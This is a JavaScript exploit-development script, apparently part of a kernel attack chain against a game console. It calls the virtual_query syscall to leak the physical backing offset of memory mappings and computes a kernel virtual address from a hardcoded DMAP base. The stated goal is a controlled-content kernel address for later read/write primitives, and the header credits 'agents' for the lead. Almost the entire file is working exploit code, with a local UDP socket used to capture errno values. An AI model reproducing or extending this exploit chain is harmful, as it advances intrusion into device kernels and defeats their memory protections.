// LINCHPIN live-solve (convergence lead from the phys(comm) agents): sys_virtual_query (0x23c)
// queries the CALLER's OWN vm_map for a VA and returns SceKernelVirtualQueryInfo incl. the
// mapping's backing DMEM offset + memoryType + isDirectMemory bit — no priv gate. phys(comm) is
// per-process dynamic (static constant ruled out), so we read it LIVE here:
//   virtual_query(0xc80004000) -> offset => comm_kernel_VA = DMAP_base + offset  (THE linchpin)
// Also query the stage backing (a regular userland page) to see if virtual_query exposes an
// offset for non-DMEM pages too (would generalize the controlled-content-VA primitive).
//
// SceKernelVirtualQueryInfo (0x48): +0x00 start +0x08 end +0x10 offset +0x18 prot(u32)
//   +0x1c memoryType(u32) +0x20 bits(isFlexible|isDirectMemory|isStack|isPooled|isCommitted) +0x24 name[32]
// DMAP_base this boot = 0xffffd89d00000000. Read-only. Lint: ./lint.sh dce_vquery.js

const SYS_VQUERY = 0x23c;
const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
// AF_INET(2), SOCK_DGRAM(2) are core.js globals.
const DMAP_BASE = 0xffffd89d00000000n;
const COMM = 0xc80004000n;
const PORT = 0x3039;
const QSZ = 0x48;

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '12': 'ENOMEM', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOTSUP' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const info1 = malloc(QSZ + 0x10); for (let i = 0; i < QSZ + 0x10; i += 8) write64(info1 + i, 0n);
  const info2 = malloc(QSZ + 0x10); for (let i = 0; i < QSZ + 0x10; i += 8) write64(info2 + i, 0n);

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  // carrier captures the COMM virtual_query errno: socket+bind first, vq_comm immediately before errcall
  const csock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]); csock.socket = true;
  const cbind = poc_syscall(SYS_BIND, [0, sa, 16]); cbind.fd = true;
  const vqc = poc_syscall(SYS_VQUERY, [COMM, 0, info1, QSZ]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); csend.fd = true;
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]); crecv.fd = true;
  const vqs = poc_syscall(SYS_VQUERY, [BigInt(backing), 0, info2, QSZ]);
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 csock,2 cbind,3 vq_comm,4 errno_ptr,5 csend,6 crecv,7 vq_stage
  st = { csock: 1, cbind: 2, vqc: 3, crecv: 6, vqs: 7,
    info1_off: info1 - backing, info2_off: info2 - backing, scratch_off: scratch - backing, backing: backing };
  return [csock, cbind, vqc, errcall, csend, crecv, vqs];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function dumpInfo(tag, off) {
  const q = (o) => stage_view.getBigUint64(off + o, true);
  const u = (o) => stage_view.getUint32(off + o, true) >>> 0;
  const start = q(0x00), end = q(0x08), offset = q(0x10);
  const prot = u(0x18), mtype = u(0x1c), bits = u(0x20);
  beacon('VQ', `${tag} start=0x${start.toString(16)} end=0x${end.toString(16)} offset=0x${offset.toString(16)} prot=0x${prot.toString(16)} mtype=${mtype} bits=0x${bits.toString(16)}`);
  return { start, end, offset, prot, mtype, bits };
}

function poc_main() {
  if (!st) { beacon('VQ', 'state missing'); flush_beacons(); return; }
  const rc = res32(st.vqc), rs = res32(st.vqs);
  const carrier_ok = res32(st.csock) >= 0 && res32(st.cbind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;

  beacon('VQ', `vq_comm=${rc} vq_stage=${rs} comm_errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  flush_beacons();

  if (rc !== 0) {
    beacon('VQ', `VERDICT virtual_query(comm) failed (ret ${rc}, errno ${carrier_ok ? errname(errno_val) : '?'}). ${errno_val === 2 ? 'ENOENT: 0xc80004000 not mapped in this process — force a dce open/create first.' : errno_val === 38 ? 'ENOSYS: 0x23c not this syscall on 14.00.' : 'inspect.'}`);
    flush_beacons();
  } else {
    const ci = dumpInfo('COMM', st.info1_off);
    flush_beacons();
    const isDmem = (ci.bits & 0x2) !== 0; // isDirectMemory bit (PS4 layout)
    const kva = DMAP_BASE + ci.offset;
    beacon('VQ', `COMM backing: offset=0x${ci.offset.toString(16)} mtype=${ci.mtype} isDirectMemory=${isDmem ? 1 : 0} => candidate comm_kernelVA = DMAP_base+offset = 0x${kva.toString(16)}`);
    beacon('VQ', `VERDICT ${ci.offset > 0n ? 'LINCHPIN LIVE-SOLVE: comm backing offset obtained. If offset is absolute phys, comm_kernelVA=0x' + kva.toString(16) + ' is controlled-content (comm is CPU-writable). VERIFY: F7-write marker there, CPU-read comm back.' : 'offset=0 — virtual_query does not expose comm phys this way; fall back to pool+0x00 read via a kernel-read primitive.'}`);
    flush_beacons();
  }

  if (rs === 0) {
    const si = dumpInfo('STAGE', st.info2_off);
    beacon('VQ', `STAGE(regular userland page) offset=0x${si.offset.toString(16)} mtype=${si.mtype} bits=0x${si.bits.toString(16)} — ${si.offset > 0n ? 'regular pages ALSO expose a backing offset; generalizes the linchpin to any controlled page.' : 'regular page offset=0 (anon, not DMEM-backed).'}`);
    flush_beacons();
  }
}
